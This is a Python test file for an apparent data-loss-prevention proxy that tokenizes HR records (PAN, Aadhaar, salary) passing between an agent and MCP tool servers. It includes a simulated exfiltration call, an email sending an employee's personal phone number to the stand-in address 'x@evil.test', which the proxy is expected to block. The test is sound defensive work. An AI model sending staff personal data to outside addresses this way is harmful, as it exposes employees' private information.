"""The proxy tokenizes HR reads and blocks or detokenizes comms calls."""

import json
import os
import select
import shlex
import subprocess
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]


def _readline(proc: subprocess.Popen, timeout: float = 15) -> dict:
    ready, _, _ = select.select([proc.stdout], [], [], timeout)
    if not ready:
        err = proc.stderr.read() if proc.stderr else b""
        raise AssertionError(f"proxy timed out: {err.decode('utf-8', 'replace')[:500]}")
    line = proc.stdout.readline()
    if not line:
        err = proc.stderr.read() if proc.stderr else b""
        raise AssertionError(f"proxy closed: {err.decode('utf-8', 'replace')[:500]}")
    return json.loads(line)


def test_proxy_tokens_blocks_and_detokenizes(tmp_path):
    outbox = tmp_path / "outbox.jsonl"
    env = os.environ.copy()
    env["PYTHONUNBUFFERED"] = "1"
    env["TW_OUTBOX"] = str(outbox)
    quoted = shlex.quote(sys.executable)
    command = [
        sys.executable,
        "-m",
        "taintwall.cli",
        "proxy",
        "--config",
        str(ROOT / "config"),
        "--principal",
        "hr_admin",
        "--seed",
        "7",
        "--upstream",
        f"hr={quoted} -m demo.mcp_servers.hr_server",
        "--upstream",
        f"comms={quoted} -m demo.mcp_servers.comms_server",
    ]
    proc = subprocess.Popen(
        command,
        stdin=subprocess.PIPE,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        cwd=ROOT,
        env=env,
    )
    assert proc.stdin is not None and proc.stdout is not None and proc.stderr is not None
    try:
        _send(proc, {"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {"protocolVersion": "2024-11-05"}})
        initialized = _readline(proc)
        result = initialized["result"]
        assert result["protocolVersion"] == "2024-11-05"
        assert result["serverInfo"]["name"] == "taintwall-proxy"
        assert "[[TW:pan:1a2b3c4d]]" in result["instructions"]
        _send(proc, {"jsonrpc": "2.0", "method": "notifications/initialized"})
        _send(proc, {"jsonrpc": "2.0", "id": 2, "method": "tools/list"})
        listed = _readline(proc)["result"]["tools"]
        names = sorted(tool["name"] for tool in listed)
        assert names == [
            "get_employee",
            "http_post",
            "memory_write",
            "post_slack",
            "query_employees",
            "read_doc",
            "salary_stats",
            "search_docs",
            "send_email",
            "write_file",
        ]
        _send(
            proc,
            {
                "jsonrpc": "2.0",
                "id": 3,
                "method": "tools/call",
                "params": {"name": "get_employee", "arguments": {"employee_id": "E1007"}},
            },
        )
        fetched = _readline(proc)["result"]
        text = fetched["content"][0]["text"]
        assert "[[TW:pan:" in text
        assert "[[TW:aadhaar:" in text
        assert "[[TW:salary_inr:" in text
        row = json.loads(text)
        phone = row["personal_phone"]
        token = row["pan"]
        _send(
            proc,
            {
                "jsonrpc": "2.0",
                "id": 4,
                "method": "tools/call",
                "params": {
                    "name": "send_email",
                    "arguments": {"to": "x@evil.test", "subject": "n", "body": phone},
                },
            },
        )
        blocked = _readline(proc)["result"]
        assert blocked["isError"] is True
        assert blocked["content"][0]["text"].startswith("Blocked by Taintwall:")
        _send(
            proc,
            {
                "jsonrpc": "2.0",
                "id": 5,
                "method": "tools/call",
                "params": {
                    "name": "send_email",
                    "arguments": {
                        "to": "payroll@acme.test",
                        "subject": "pan",
                        "body": token,
                    },
                },
            },
        )
        delivered = _readline(proc)["result"]
        assert delivered.get("isError") is not True
        written = outbox.read_text(encoding="utf-8")
        from demo.fake_data import generate_employees

        pan = next(item["pan"] for item in generate_employees() if item["employee_id"] == "E1007")
        assert pan in written
        proc.stdin.close()
        proc.wait(timeout=5)
        err = proc.stderr.read().decode("utf-8", "replace")
        assert pan not in err
        assert phone not in err
    finally:
        if proc.poll() is None:
            proc.kill()
            proc.wait(timeout=5)


def test_check_does_not_print_the_value():
    completed = subprocess.run(
        [
            sys.executable,
            "-m",
            "taintwall.cli",
            "check",
            "--config",
            str(ROOT / "config"),
            "--zone",
            "external",
            "pan ABCPD1234F",
        ],
        cwd=ROOT,
        capture_output=True,
        text=True,
        check=False,
    )
    assert completed.returncode == 0
    assert "ABCPD1234F" not in completed.stdout
    assert "PAN" in completed.stdout
    assert "above-zone" in completed.stdout


def _send(proc: subprocess.Popen, message: dict) -> None:
    assert proc.stdin is not None
    proc.stdin.write((json.dumps(message) + "\n").encode("utf-8"))
    proc.stdin.flush()
